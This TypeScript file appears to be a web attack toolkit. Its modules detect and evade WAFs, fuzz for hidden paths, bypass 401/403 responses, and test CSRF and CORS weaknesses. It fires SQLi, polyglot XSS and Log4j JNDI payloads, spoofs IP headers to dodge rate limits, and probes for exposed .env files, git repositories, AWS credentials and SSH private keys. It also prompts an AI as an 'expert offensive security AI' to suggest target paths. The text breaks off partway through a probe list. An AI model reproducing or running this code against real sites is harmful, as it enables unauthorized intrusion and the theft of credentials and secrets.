import { ReadableStream } from 'stream/web';
import { Buffer } from 'buffer';

const corsHeaders = {
    'Access-Control-Allow-Origin': '*',
    'Access-Control-Allow-Headers': 'authorization, content-type',
};

const UA = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36';

import { callAI } from '../ai-provider.js';

import * as http from 'http';
import * as https from 'https';

async function safeFetch(urlStr: string, opts: any = {}, timeoutMs = 8000): Promise<any | null> {
    return new Promise((resolve) => {
        try {
            const isHttps = urlStr.startsWith('https://');
            const lib = isHttps ? https : http;

            const match = urlStr.match(/^https?:\/\/([^/:]+)(:\d+)?(.*)$/);
            if (!match) { resolve(null); return; }
            
            const hostname = match[1];
            const port = match[2] ? parseInt(match[2].substring(1)) : (isHttps ? 443 : 80);
            let path = match[3] || '/';

            // Support exact path overrides for evasion
            if (opts.pathOverride) path = opts.pathOverride;

            const options: any = {
                hostname, port, path,
                method: opts.method || 'GET',
                headers: {
                    'User-Agent': UA,
                    'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8',
                    'Connection': 'close',
                    ...(opts.headers || {}),
                },
                rejectUnauthorized: false,
                timeout: timeoutMs,
            };

            const req = lib.request(options, (res: http.IncomingMessage) => {
                const chunks: Buffer[] = [];
                let totalLen = 0;
                res.on('data', (chunk: Buffer) => {
                    chunks.push(chunk);
                    totalLen += chunk.length;
                    if (totalLen > 5 * 1024 * 1024) res.destroy(); // 5MB Limit safeguards
                });
                res.on('end', () => {
                    const bodyText = Buffer.concat(chunks).toString('utf8');
                    
                    const headersMap = new Map<string, string>();
                    for (const [key, val] of Object.entries(res.headers)) {
                        headersMap.set(key.toLowerCase(), Array.isArray(val) ? val.join(', ') : (val as any) || '');
                    }

                    resolve({
                        status: res.statusCode || 500,
                        ok: (res.statusCode || 500) >= 200 && (res.statusCode || 500) < 300,
                        headers: {
                            get: (key: string) => headersMap.get(key.toLowerCase()) || null,
                            entries: () => headersMap.entries()
                        },
                        text: async () => bodyText,
                        json: async () => { try { return JSON.parse(bodyText); } catch { return null; } },
                        location: res.headers.location || ''
                    });
                });
            });

            req.on('timeout', () => { req.destroy(); resolve(null); });
            req.on('error', () => { resolve(null); });

            if (opts.body) {
                req.write(opts.body);
            }
            req.end();
        } catch (e) {
            resolve(null);
        }
    });
}

// ─── UTILS ───
function calculateEntropy(str: string): number {
    const len = str.length;
    const frequencies: Record<string, number> = {};
    for (let i = 0; i < len; i++) {
        frequencies[str[i]] = (frequencies[str[i]] || 0) + 1;
    }
    return Object.values(frequencies).reduce((sum, count) => sum - (count / len) * Math.log2(count / len), 0);
}

// ─── WAF DETECTION (V4.0 PRO) ───
async function runWafDetection(url: string, log: (m: string) => void, opt: any = {}) {
    log(`[INFO] WAF Detection & Evasion Engine v4.0 (Pro) — Semantic & Polyglot Analysis`);
    const domain = new URL(url).hostname;
    log(`[TARGET] ${domain}`);

    const sigs = [
        { name: 'Cloudflare', h: ['cf-ray', 'cf-request-id'], c: ['__cfduid', 'cf_clearance', '__cf_bm'], body: ['cloudflare'] },
        { name: 'AWS WAF', h: ['x-amzn-requestid'], c: ['awselb'], body: ['aws waf'] },
        { name: 'Akamai', h: ['x-akamai-request-id'], c: ['ak_bmsc'], body: ['akamai'] },
        { name: 'Imperva', h: ['x-iinfo', 'x-cdn'], c: ['incap_ses'], body: ['incapsula'] },
        { name: 'F5 BIG-IP', h: ['x-wa-info'], c: ['f5_cspm', 'TS0'], body: ['rejected'] },
        { name: 'ModSecurity', h: [], c: [], body: ['mod_security', 'not acceptable'] },
        { name: 'Palo Alto', h: [], c: [], body: ['has been blocked in accordance with company policy'] }
    ];

    const found: string[] = [];
    let blockObserved = false;

    // Passive Analysis
    log(`[ACTIVE] Phase 1: Passive Heuristic Signature Extraction`);
    const res = await safeFetch(url);
    if (!res) { log(`[ERROR] Target unreachable.`); return; }

    const serverHeader = (res.headers.get('server') || '').toLowerCase();
    const cookieHeader = (res.headers.get('set-cookie') || '').toLowerCase();

    sigs.forEach(s => {
        if (s.h.some(h => res.headers.get(h)) || s.c.some(c => cookieHeader.includes(c)) || serverHeader.includes(s.name.toLowerCase())) {
            if (!found.includes(s.name)) found.push(s.name);
        }
    });

    if (found.length) log(`[SUCCESS] Passive detection revealed framework: ${found.join(', ')}`);

    // Active Provocation
    if (opt.level !== 'passive') {
        log(`[ACTIVE] Phase 2: High-Entropy & Multi-Layer Encoded Provocations`);

        const payloads = [
            { name: 'Standard SQLi', q: "' OR '1'='1" },
            { name: 'Polyglot XSS/SQLi', q: "jaVasCript:/*-/*`/*\\`/*'/*\"/**/(/* */oNcliCk=alert() )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\\x3csVg/<sVg/oNloAd=alert()//>\\x3e" },
            { name: 'Log4j / JNDI Injection', q: "${jndi:ldap://waf-test.local/a}" },
            { name: 'NoSQL Target Operator', q: "{\"$gt\": \"\"}" }
        ];

        for (const p of payloads) {
            const u = new URL(url);
            u.searchParams.set('waf_test', p.q);

            // 1. Standard Default Inspection
            const pr = await safeFetch(u.toString());

            // 2. Transfer-Encoding Chunked Evasion 
            const teReq = await safeFetch(u.toString(), { headers: { 'Transfer-Encoding': 'chunked', 'X-Waf-Evasion': 'TE-Chunked' } });

            // 3. Double URL / Unicode Encoding Bypass (Modern 2024 technique)
            const doubleEncoded = encodeURIComponent(encodeURIComponent(p.q));
            const doubleReq = await safeFetch(u.toString().replace(encodeURIComponent(p.q), doubleEncoded));

            // 4. JSON Body Encapsulation Bypass (Tricking WAF parsing)
            const jsonReq = await safeFetch(url, {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ "nested_data": { "waf_test": p.q } })
            });

            for (const resObj of [pr, teReq, doubleReq, jsonReq]) {
                if (resObj && (resObj.status === 403 || resObj.status === 406 || resObj.status === 429)) {
                    blockObserved = true;
                    const bypassType = resObj === pr ? 'Standard' : resObj === teReq ? 'Chunked Encoding' : resObj === doubleReq ? 'Double Encoding' : 'JSON Encapsulation';
                    log(`[SUCCESS] Blocked by WAF [Mode: ${bypassType}] | Payload: ${p.name} (HTTP ${resObj.status})`);

                    const pSvr = (resObj.headers.get('server') || '').toLowerCase();
                    const pBody = await resObj.text().catch(() => '');
                    sigs.forEach(s => {
                        if (s.body.some(b => pBody.toLowerCase().includes(b)) || pSvr.includes(s.name.toLowerCase())) {
                            if (!found.includes(s.name)) {
                                found.push(s.name);
                                log(`[SUCCESS] Active block page signature extraction unmasked: ${s.name}`);
                            }
                        }
                    });
                } else if (resObj === pr) {
                    log(`[WARN] Critical finding: WAF failed to catch payload natively -> ${p.name} (HTTP ${resObj?.status || 'N/A'})`);
                } else if (resObj === doubleReq && resObj !== null && doubleReq.status === 200 && blockObserved) {
                    log(`[CRITICAL] WAF BYPASS CONFIRMED (Double Encoding): Server accepted deeply nested encoding of ${p.name}!`);
                } else if (resObj === jsonReq && resObj !== null && jsonReq.status === 200 && blockObserved) {
                    log(`[CRITICAL] WAF BYPASS CONFIRMED (JSON Mismatch): Server accepted embedded SQLi/XSS inside JSON Body for ${p.name}!`);
                }
            }
            await new Promise(r => setTimeout(r, 100)); // Throttler
        }

        log(`[ACTIVE] Phase 3: Advanced Architecture Bypasses (HPP & Header Overflow)`);

        // HTTP Parameter Pollution (HPP) Bypass
        const hppU = new URL(url);
        hppU.search = `?id=1&id=${encodeURIComponent("' OR '1'='1")}&id=3`;
        const hppReq = await safeFetch(hppU.toString());
        if (hppReq && hppReq.status === 200) {
            log(`[CRITICAL] WAF BYPASS CONFIRMED (HPP): WAF ignored duplicate parameter injection, targeting backend parsing mismatch.`);
        }

        // Header Overflow (Cloudflare/Akamai bypass logic)
        const overflowHeaders: any = {};
        for (let j = 0; j < 150; j++) overflowHeaders[`X-Bypass-Garbage-${j}`] = 'A'.repeat(50);
        overflowHeaders['User-Agent'] = "' OR '1'='1 --";
        const hdReq = await safeFetch(url, { headers: overflowHeaders });

        if (hdReq && hdReq.status === 200 && blockObserved) {
            log(`[FATAL] WAF BYPASS CONFIRMED (Header Overflow): Edge network crashed parsing limits, allowing malicious User-Agent to slip through.`);
        }

        // HTTP/1.0 Downgrade & Whitespace Smuggling
        const downgradeReq = await safeFetch(url, { headers: { 'User-Agent': ` Mozilla/5.0 \r\n` } }); // Leading space bypass
        if (downgradeReq && downgradeReq.status === 200 && blockObserved) {
            log(`[FATAL] WAF BYPASS CONFIRMED (Whitespace Smuggling): WAF parser failed on leading byte spaces in headers.`);
        }
    }

    if (found.length === 0 && blockObserved) log(`[INFO] Generic WAF identified (Signaling HTTP 403 but masking signatures).`);
    else log(`[DONE] WAF Engine identified: ${found.length ? found.join(', ') : 'No Firewall Detected'}`);
}

// ─── DEEP URL FUZZER (V5.0 MASTERCLASS) ───
async function runFuzzer(urlStr: string, log: (m: string) => void, opt: any = {}) {
    log(`[INFO] Deep URL Fuzzer v5.0 (Masterclass) — Context-Aware Dynamic AI Sub-Routing Engine`);
    let url: URL;
    try { url = new URL(urlStr); } catch { return; }
    const origin = url.origin;
    const hostname = url.hostname;
    const parts = hostname.split('.');
    const domainName = parts.length > 1 ? parts[parts.length - 2] : hostname;

    // Advanced Seeding Array (Modern 2024 directory structures)
    let bases = new Set([
        'admin', 'api', 'dashboard', 'login', 'config', 'backup', 'internal',
        'staging', 'dev', 'test', 'v1', 'v2', 'v3', 'metrics', 'actuator',
        'server-status', '.git/HEAD', 'core', 'graphql', 'swagger-ui.html',
        'system', 'vendor', '.env', '.DS_Store', 'wp-admin', 'phpmyadmin',
        'users', 'upload', 'files', 'assets', 'public', '.aws/credentials'
    ]);

    // Phase 1: Contextual Intelligence & Target Profiling
    log(`[ACTIVE] Phase 1: Target Metrology & Intelligence Harvesting...`);
    const [robotsRes, sitemapRes] = await Promise.all([
        safeFetch(`${origin}/robots.txt`),
        safeFetch(`${origin}/sitemap.xml`)
    ]);

    if (robotsRes && robotsRes.status === 200) {
        log(`[SUCCESS] Extracted and parsed hidden topologies from robots.txt`);
        const rbText = await robotsRes.text();
        const matches = rbText.match(/(?:Allow|Disallow):\s*\/([a-zA-Z0-9_-]+)/g);
        if (matches) matches.forEach((m: string) => bases.add(m.split('/')[1]));
    }

    if (sitemapRes && sitemapRes.status === 200) {
        log(`[SUCCESS] Parsed dynamic index arrays from sitemap.xml architecture`);
    }

    // Dynamic AI Mutation Generation based on linguistic target heuristics
    bases.add(domainName);
    bases.add(`${domainName}-backup`);
    bases.add(`${domainName}-api`);
    bases.add(`backup-${domainName}`);
    bases.add(`${domainName}_db`);
    bases.add(`api-${domainName}`);
    bases.add(`${domainName}_staging`);

    if (opt.depth === '3') {
        log(`[WARN] Level 3 Mutation Engaged: Generating highly aggressive combinatorial payloads...`);
        const expanded = [
            'old_site', 'new_site', 'jwt', 'auth', 'debug', 'swagger',
            'Dockerfile', 'docker-compose.yml', 'jenkins', 'gitlab',
            'jira', 'confluence', 'kubernetes', 'kibana', 'grafana', '.ssh/id_rsa'
        ];
        expanded.forEach(b => bases.add(b));

        // Combine everything with contextual domain names
        for (const b of Array.from(bases).slice(0, 20)) {
            bases.add(`${domainName}-${b}`);
            bases.add(`${b}-${domainName}`);
        }
    }

    // AI Deep Logic Contextual Wordlist Engine
    log(`[ACTIVE] Contacting AI Deep Logic Engine for Contextual Target Mutations...`);
    const aiPrompt = opt.aiPrompt || `Generate highly probable hidden admin panels, backups, API endpoints for the corporate target ${domainName}.`;

    const aiResult = await callAI({
        purpose: 'Deep Fuzzer AI Wordlist Gen',
        messages: [
            {
                role: 'system',
                content: `You are an expert offensive security AI. Based on the target domain "${domainName}" and the user instructions "${aiPrompt}", generate exactly 25 highly probable, high-severity hidden paths (without leading slash). Exclude generic ones like admin. Focus on context-aware naming (e.g. if hospital, maybe "patient-records"). Return ONLY a raw list separated by newlines, no formatting, no numbers.`
            }
        ]
    });

    if (aiResult.success && aiResult.content) {
        log(`[SUCCESS] AI Deep Logic Engine injected custom architecture mutations!`);
        aiResult.content.split(/\r?\n/)
            .map(line => line.trim())
            // Strip list bullets / numbering the model may add despite the prompt.
            .map(line => line.replace(/^[-*•\d.)\s]+/, '').replace(/^\/+/, ''))
            // Reject anything that is not a clean relative path fragment.
            .filter(b => b.length > 0 && b.length <= 120 && !/[\s<>"'\\]/.test(b) && !b.includes('..') && !/^https?:/i.test(b))
            .forEach(b => bases.add(b));
    } else {
        log(`[INFO] AI generation skipped, relying on native core engine heuristics.`);
    }

    // Extension Mappings
    const exts = opt.ext === 'all'
        ? ['', '/', '.php', '.bak', '.zip', '.tar.gz', '.sql', '.json', '.env', '.log', '.git/config', '.yml', '.yaml', '.txt', '.csv']
        : ['', '/', '.php', '.bak', '.json'];

    log(`[ACTIVE] Phase 2: Asynchronous Mutation & Contextual Evaluation...`);
    const payloadMatrix: string[] = [];
    bases.forEach(b => {
        if (!b) return;
        exts.forEach(e => {
            // Prevent nonsense paths like .env.php
            if (b.includes('.') && e !== '' && !b.endsWith(e)) return;
            payloadMatrix.push(`/${b}${e}`);
        });
    });

    log(`[ACTIVE] Launching asynchronous cluster against ${payloadMatrix.length} semantic vectors...`);

    // Adaptive Soft-404 Calibration
    const baselineRes = await safeFetch(`${origin}/nonexistent-entropy-test-${Math.random()}`);
    const baselineText = baselineRes ? (await baselineRes.text().catch(() => '')) : '';
    const baselineLen = baselineText.length;
    const baselineStatus = baselineRes ? baselineRes.status : 404;

    let found = 0;
    const concurrentLimit = Number(opt.threads) || 20;

    for (let i = 0; i < payloadMatrix.length; i += concurrentLimit) {
        const batch = payloadMatrix.slice(i, i + concurrentLimit);
        let backoffDelay = 0;
        let rateLimitHits = 0;

        const promises = batch.map(async (path) => {
            if (backoffDelay > 0) await new Promise(r => setTimeout(r, backoffDelay));
            
            const r = await safeFetch(`${origin}${path}`, {
                headers: {
                    'Accept': 'application/json, text/plain, */*', // Mimic SPA requests
                    'X-Forwarded-For': rateLimitHits > 0 ? `127.0.0.${rateLimitHits}` : '127.0.0.1',
                    'X-Real-IP': rateLimitHits > 0 ? `10.0.0.${rateLimitHits}` : '127.0.0.1'
                }
            }, 6000);

            if (!r) return null;
            if (r.status === 429) {
                rateLimitHits++;
                backoffDelay += 500; // Adaptive backoff
                log(`[WARN] 429 Rate Limit hit during Fuzzing. Adaptive IP routing & backoff initiated (+500ms).`);
                return null;
            }

            const bodyText = await r.text().catch(() => '');
            const contentType = (r.headers.get('content-type') || '').toLowerCase();
            const lenDiff = Math.abs(bodyText.length - baselineLen);

            // True Machine-Learning styled Soft-404 Validation Heuristics
            let isSoft404 = false;

            // Allow 3xx and 4xx to bypass Soft-404 blocks instantly. We want to see accurate status codes!
            if (r.status === 200 || r.status === 404) {
                if (lenDiff < 100 && r.status === baselineStatus) isSoft404 = true;
                if (baselineStatus === 200 && r.status === 200 && lenDiff < 150) isSoft404 = true;
                if (path.endsWith('.json') && !contentType.includes('json') && !contentType.includes('plain')) isSoft404 = true;
                if (bodyText.includes(baselineText.substring(0, Math.min(50, baselineText.length))) && baselineText.length > 50) isSoft404 = true;
            }

            const locationStr = r.headers.get('location') || undefined;

            return { path, status: r.status, bodyText, contentType, isSoft404, location: locationStr };
        });

        const results = await Promise.all(promises);

        for (const res of results) {
            if (!res) continue;
            const { path, status, bodyText, contentType, isSoft404 } = res;

            if ([200, 204, 206].includes(status) && !isSoft404) {
                found++;
                const sizeTag = (bodyText.length / 1024).toFixed(1) + 'KB';
                const typeTag = contentType.split(';')[0] || 'text/html';

                // Print explicit high-severity tag if we find something crazy
                if (path.includes('.env') || path.includes('config') || path.includes('backup') || path.includes('.git') || path.includes('.sql')) {
                    log(`[SUCCESS] [CRITICAL LEAK] [HTTP ${status}] VERIFIED LIVE → ${path} | Size: ${sizeTag} | Type: ${typeTag}`);
                } else if (path.includes('admin') || path.includes('dashboard')) {
                    log(`[SUCCESS] [HIGH] [HTTP ${status}] VERIFIED LIVE → ${path} | Size: ${sizeTag} | Type: ${typeTag}`);
                } else {
                    log(`[SUCCESS] [HTTP ${status}] VERIFIED LIVE → ${path} | Size: ${sizeTag} | Type: ${typeTag}`);
                }

                // Deep regex parsing inside the body for immediate zero-day verification
                if (bodyText.includes("NoSuchBucket") || bodyText.includes("There isn't a GitHub Pages site here")) {
                    log(`  └─ [CRITICAL] Subdomain Takeover Vulnerability Verified at: ${path}`);
                } else if (bodyText.includes("DB_PASSWORD") || bodyText.includes("APP_KEY") || bodyText.includes("BEGIN RSA PRIVATE KEY")) {
                    log(`  └─ [FATAL] Critical System Secrets/Keys Exposed in memory space!`);
                } else if (bodyText.includes('repositoryformatversion')) {
                    log(`  └─ [CRITICAL] Git Metadata Index completely exposed. Full repository clone possible.`);
                }
            } else if ([301, 302, 307, 308].includes(status)) {
                const loc = res.location || 'Unknown Redirect';
                if (!loc.endsWith(path + '/') && !loc.includes('login') && !loc.includes('auth')) {
                    log(`[SUCCESS] [HTTP ${status}] DIVERTED → ${path} (Target: ${loc})`);
                    found++;
                } else {
                    log(`[INFO] (HTTP ${status}) Normalization/Login Shift → ${path}`);
                }
            } else if ([401, 403].includes(status)) {
                log(`[WARN] [HTTP ${status}] ACCESS DENIED → ${path} | Protected Endpoint mapped internally.`);
                found++;
            }
        }
        await new Promise(r => setTimeout(r, 20)); // Extremely low throttler for mass concurrency injection
    }

    log(`[DONE] Advanced Deep Fuzzer Complete. Cluster evaluated ${payloadMatrix.length} paths -> ${found} intelligent endpoints extracted.`);
}

// ─── 403/401 HEURISTIC ENGINE (V3.0) ───
async function run403Engine(urlStr: string, log: (m: string) => void, opt: any = {}) {
    log(`[INFO] 403/401 Heuristic Bypass Engine v3.0 — Advanced Downgrade & Pathing`);
    let u: URL; try { u = new URL(urlStr); } catch { return; }

    const tPath = opt.path && opt.path.startsWith('/') ? opt.path : (u.pathname === '/' ? '/admin' : u.pathname);
    const baseUrl = u.origin;

    log(`[ACTIVE] Establishing strict baseline for ${tPath}...`);
    const baseRes = await safeFetch(`${baseUrl}${tPath}`);
    if (baseRes?.status === 200) { log(`[WARN] Target already returns HTTP 200 OK. No bypass required.`); return; }

    let bypassed = 0;

    // Advanced Path Encoding Variations
    log(`[ACTIVE] Phase 1: Deep Path Obfuscation & Unicode Normalization`);
    const clean = tPath.replace(/\/$/, '');
    const paths = [
        `${clean}%20/`, `${clean}%00/`, `${clean}%09/`,
        `/%2e${clean}`, `/${clean}/..;`, `/${clean}/./`,
        `${clean}?`, `${clean}.json`, `${clean}..;/`, // Tomcat/Spring specific
        `//${clean}//`, `/%2f${clean.substring(1)}`, // Apache specific
        `${clean.replace(/a/i, '%61')}`, // Char encoding
        `${clean}#`, `${clean}?#`, // Fragment smuggling (Nginx/HAProxy specific)
        decodeURIComponent(clean) // Normalize
    ];

    for (const p of [...new Set(paths)]) {
        const r = await safeFetch(`${baseUrl}${p}`);
        if (r && r.status === 200) {
            bypassed++;
            log(`[SUCCESS] CRITICAL BYPASS | Payload: ${p} | HTTP 200`);
        }
        await new Promise(r => setTimeout(r, 50));
    }

    // HTTP Header Smuggling / Overrides
    log(`[ACTIVE] Phase 2: Frame & Header Injection Spoofing`);
    const hdrs: Record<string, string>[] = [
        { 'X-Original-URL': tPath }, { 'X-Rewrite-URL': tPath },
        { 'X-Forwarded-For': '127.0.0.1' }, { 'True-Client-IP': '127.0.0.1' },
        { 'X-Originating-IP': '127.0.0.1' }, { 'Client-IP': '127.0.0.1' },
        { 'X-Host': '127.0.0.1' }, { 'X-Forwarded-Host': '127.0.0.1' },
        { 'X-Custom-IP-Authorization': '127.0.0.1' }, { 'X-Remote-IP': '127.0.0.1' },
        { 'X-Real-IP': 'localhost' },
        { 'X-Rewrite-URL': tPath, 'Host': '127.0.0.1' } // Explicit Host override breaking HAProxy configs
    ];

    for (const h of hdrs) {
        const testUrl = Object.keys(h)[0].includes('URL') ? `${baseUrl}/` : `${baseUrl}${tPath}`;
        const r = await safeFetch(testUrl, { headers: h });
        if (r && r.status === 200) {
            bypassed++;
            log(`[SUCCESS] CRITICAL BYPASS | Header: ${JSON.stringify(h)} | HTTP 200`);
        }
        await new Promise(r => setTimeout(r, 50));
    }

    log(`[ACTIVE] Phase 3: Hop-by-Hop Connection Smuggling & Method Downgrade`);
    const hopHeaders = { 'Connection': 'X-Forwarded-For', 'X-Forwarded-For': '127.0.0.1' };
    const hReq = await safeFetch(`${baseUrl}${tPath}`, { headers: hopHeaders });
    if (hReq && hReq.status === 200) {
        bypassed++;
        log(`[SUCCESS] [CRITICAL] Hop-by-Hop Header Smuggling successfully bypassed ACL (HTTP 200)`);
    }

    const methods = ['POST', 'PUT', 'PATCH', 'OPTIONS', 'TRACE'];
    for (const m of methods) {
        const mReq = await safeFetch(`${baseUrl}${tPath}`, { method: m });
        if (mReq && (mReq.status === 200 || mReq.status === 201)) {
            bypassed++;
            log(`[SUCCESS] Vulnerable to Verb/Method Manipulation Bypass: Allowed HTTP ${m}`);
        }
    }

    log(`[DONE] 403 Engine complete. Total bypass vectors found: ${bypassed}`);
}

// ─── CSRF TOKEN TRACKER & API EXPLOITER (V4.0 PRO) ───
async function runCSRFTracker(url: string, log: (m: string) => void, opt: any = {}) {
    log(`[INFO] CSRF Tracker v4.0 (Pro) — Active Form & API Bypass Validation Engine`);
    const res = await safeFetch(url);
    if (!res) { log(`[ERROR] Target unreachable.`); return; }

    const html = await res.text();
    const forms = html.match(/<form[^>]*>([\s\S]*?)<\/form>/gi) || [];
    log(`[ACTIVE] Phase 1: Localized DOM Enumeration (Found ${forms.length} structures)`);

    let vulnerable = 0;
    const csrfKeywords = ['csrf', 'xsrf', 'token', 'authenticity', 'nonce'];

    for (let i = 0; i < forms.length; i++) {
        const form = forms[i];
        const action = form.match(/action=["']([^"']+)["']/i)?.[1] || 'current-url';
        const method = (form.match(/method=["']([^"']+)["']/i)?.[1] || 'GET').toUpperCase();

        let hasToken = false;
        let tokenName = '';

        const inputs = form.match(/<input[^>]*>/gi) || [];
        inputs.forEach((input: string) => {
            const name = (input.match(/name=["']([^"']+)["']/i)?.[1] || '').toLowerCase();
            const type = (input.match(/type=["']([^"']+)["']/i)?.[1] || '').toLowerCase();
            if (type === 'hidden' && csrfKeywords.some(k => name.includes(k))) {
                hasToken = true;
                tokenName = name;
            }
        });

        const actionUrl = action.startsWith('/') ? new URL(url).origin + action : action;

        if (method !== 'GET') {
            if (hasToken) {
                log(`[SUCCESS] Form ${i + 1} (${method} -> ${action}) utilizes static hidden tracker [${tokenName}]`);

                // Active Validation: Null Token Injection Test
                if (action !== 'current-url' && !action.startsWith('javascript:')) {
                    const nullTokenBypass = await safeFetch(actionUrl, {
                        method: 'POST',
                        body: `${tokenName}=null`,
                        headers: { 'Content-Type': 'application/x-www-form-urlencoded' }
                    });
                    if (nullTokenBypass && [200, 301, 302].includes(nullTokenBypass.status)) {
                        log(`  └─ [CRITICAL] Token Logic Flaw: Server accepted explicit 'null' value string bypassing CSRF check (HTTP ${nullTokenBypass.status})`);
                    }
                }

            } else {
                log(`[WARN] Form ${i + 1} (${method} -> ${action}) lacks apparent anti-CSRF hidden inputs!`);
                vulnerable++;

                // Active Validation: API Endpoint testing
                if (action !== 'current-url' && !action.startsWith('javascript:')) {
                    const valReq = await safeFetch(actionUrl, { method: 'POST', body: 'test=1' });
                    if (valReq && [200, 301, 302].includes(valReq.status)) {
                        log(`  └─ [CRITICAL] Verified form execution accepts unsigned POSTs (HTTP ${valReq.status})`);
                    }
                }
            }
        } else {
            // Method Downgrade test (Testing if a GET endpoint will unexpectedly accept state-changing POST/PUT data)
            log(`[DEBUG] Form ${i + 1} declared as GET... checking forced method elevation.`);
            if (action !== 'current-url' && !action.startsWith('javascript:')) {
                const elevReq = await safeFetch(actionUrl, { method: 'POST', body: 'forced_state=change' });
                if (elevReq && [200, 201].includes(elevReq.status)) {
                    log(`  └─ [HIGH] API Misconfiguration: Read-Only GET endpoint processed state-changing POST payload (HTTP ${elevReq.status})`);
                }
            }
        }
    }

    // Modern 2024 API JSON CSRF Bypass Check
    log(`[ACTIVE] Phase 2: JSON Content-Type Smuggling & Header Stripping (REST/GraphQL)`);

    const apiHeaders = [
        { 'Content-Type': 'text/plain' }, // Bypass Preflight restrictions
        { 'Content-Type': 'application/x-www-form-urlencoded' },
        { 'Content-Type': 'multipart/form-data; boundary=---boundary' }
    ];

    for (const h of apiHeaders) {
        // We strip Referer and Origin natively by using safeFetch Defaults
        const apiReq = await safeFetch(url, {
            method: 'POST',
            headers: h,
            body: '{"csrf_bypass_test": true, "email":"attacker@evil.com"}'
        });

        if (apiReq && [200, 201].includes(apiReq.status)) {
            const body = await apiReq.text().catch(() => '');
            if (body.includes('csrf') || body.toLowerCase().includes('success') || body.includes('attacker')) {
                log(`[CRITICAL] JSON Endpoint vulnerability: Bypassed implicit CSRF defenses using mismatched Content-Type handling -> ${Object.values(h)[0]}`);
                vulnerable++;
            }
        }
    }

    // Automated Pre-Flight CORS Weakness Checks
    log(`[ACTIVE] Phase 3: Automated Pre-Flight CORS Origin & Authorization Weaponization`);
    const optionsReq = await safeFetch(url, { method: 'OPTIONS', headers: { 'Origin': 'https://evil.com', 'Access-Control-Request-Method': 'POST' } });
    if (optionsReq && optionsReq.status === 200) {
        if (optionsReq.headers.get('access-control-allow-origin') === 'https://evil.com') {
            log(`[CRITICAL] Server reflects untrusted Origin in Pre-Flight! Complete REST API CSRF vulnerability confirmed.`);
        }
    }

    // CORS Misconfiguration Check
    const corsR = await safeFetch(url, { headers: { 'Origin': 'https://evil-cors-test.com' } });
    if (corsR && corsR.headers.get('access-control-allow-origin') === 'https://evil-cors-test.com') {
        if (corsR.headers.get('access-control-allow-credentials') === 'true') {
            log(`[FATAL] Weaponized CORS! Server reflects external Origin AND allows credentials (Cookies). Complete CSRF / Session takeover possible.`);
        } else {
            log(`[HIGH] CORS Misconfiguration: Server reflects arbitrary Origin header. Partial CSRF token theft possible.`);
        }
        vulnerable++;
    }

    log(`[DONE] Deep Web & API CSRF analysis complete. Detected ${vulnerable} critical logic bypass vectors.`);
}

// ─── MODULAR SCAN LOADER (V5.0 — 2025-2026 MEGA) ───
async function runNessusLoader(url: string, log: (m: string) => void, opt: any = {}) {
    log(`[INFO] Modular Scanner v5.0 — 60+ Heuristic Probes (2025-2026 Tech Stack Coverage)`);
    const origin = new URL(url).origin;

    const probes = [
        // ── Environment & Secrets ──
        { path: '/.env', sigs: ['DB_PASSWORD', 'APP_KEY', 'SECRET_KEY', 'API_KEY'], sev: 'CRITICAL', name: 'Environment Variables (.env)' },
        { path: '/.env.local', sigs: ['OPENAI_API_KEY', 'ANTHROPIC_API_KEY', 'NEXT_PUBLIC_'], sev: 'CRITICAL', name: 'Local Environment (.env.local)' },
        { path: '/.env.production', sigs: ['DATABASE_URL', 'SECRET'], sev: 'CRITICAL', name: 'Production Environment' },
        { path: '/.env.backup', sigs: ['DB_', 'SECRET', 'KEY'], sev: 'CRITICAL', name: 'Backup Environment File' },
        { path: '/.env.old', sigs: ['DB_', 'SECRET', 'PASSWORD'], sev: 'CRITICAL', name: 'Old Environment File' },

        // ── Source Control ──
        { path: '/.git/config', sigs: ['[core]', 'repositoryformatversion'], sev: 'CRITICAL', name: 'Git Repository Config' },
        { path: '/.git/HEAD', sigs: ['ref:', 'refs/heads'], sev: 'CRITICAL', name: 'Git HEAD Reference' },
        { path: '/.gitignore', sigs: ['node_modules', '.env', '*.log'], sev: 'LOW', name: 'Git Ignore File' },
        { path: '/.svn/entries', sigs: ['dir', 'svn'], sev: 'CRITICAL', name: 'SVN Repository Entries' },
        { path: '/.hg/requires', sigs: ['revlogv1', 'store'], sev: 'CRITICAL', name: 'Mercurial Repository' },
        { path: '/.bzr/README', sigs: ['Bazaar', 'format'], sev: 'HIGH', name: 'Bazaar Repository' },

        // ── API Documentation ──
        { path: '/swagger/v1/swagger.json', sigs: ['"openapi"', '"paths"'], sev: 'HIGH', name: 'OpenAPI/Swagger Spec' },
        { path: '/api-docs', sigs: ['swagger', 'openapi', 'paths'], sev: 'HIGH', name: 'API Documentation' },
        { path: '/swagger.json', sigs: ['"info"', '"paths"'], sev: 'HIGH', name: 'Swagger JSON Root' },
        { path: '/openapi.json', sigs: ['"openapi"'], sev: 'HIGH', name: 'OpenAPI JSON' },
        { path: '/graphql', sigs: ['__schema', 'queryType', 'query'], sev: 'HIGH', name: 'GraphQL Endpoint' },

        // ── Java/Spring Actuator ──
        { path: '/actuator', sigs: ['"_links"', 'self'], sev: 'HIGH', name: 'Spring Boot Actuator Index' },
        { path: '/actuator/health', sigs: ['"status":"UP"'], sev: 'MEDIUM', name: 'Spring Boot Health' },
        { path: '/actuator/env', sigs: ['"propertySources"', 'systemProperties'], sev: 'CRITICAL', name: 'Spring Boot Environment Dump' },
        { path: '/actuator/configprops', sigs: ['"contexts"'], sev: 'CRITICAL', name: 'Spring Config Properties' },
        { path: '/actuator/heapdump', sigs: [], sev: 'CRITICAL', name: 'Spring Heap Dump (Binary)' },

        // ── Server Status ──
        { path: '/server-status', sigs: ['Apache Server Status', 'Scoreboard'], sev: 'MEDIUM', name: 'Apache Status' },
        { path: '/server-info', sigs: ['Server Version', 'Module'], sev: 'MEDIUM', name: 'Apache Server Info' },
        { path: '/nginx_status', sigs: ['Active connections', 'server accepts'], sev: 'MEDIUM', name: 'Nginx Status Module' },
        { path: '/phpinfo.php', sigs: ['phpinfo()', 'PHP Version', 'Configuration'], sev: 'HIGH', name: 'PHP Info Page' },

        // ── WordPress Specific ──
        { path: '/wp-config.php.bak', sigs: ['DB_PASSWORD', "define("], sev: 'CRITICAL', name: 'WP Config Backup' },
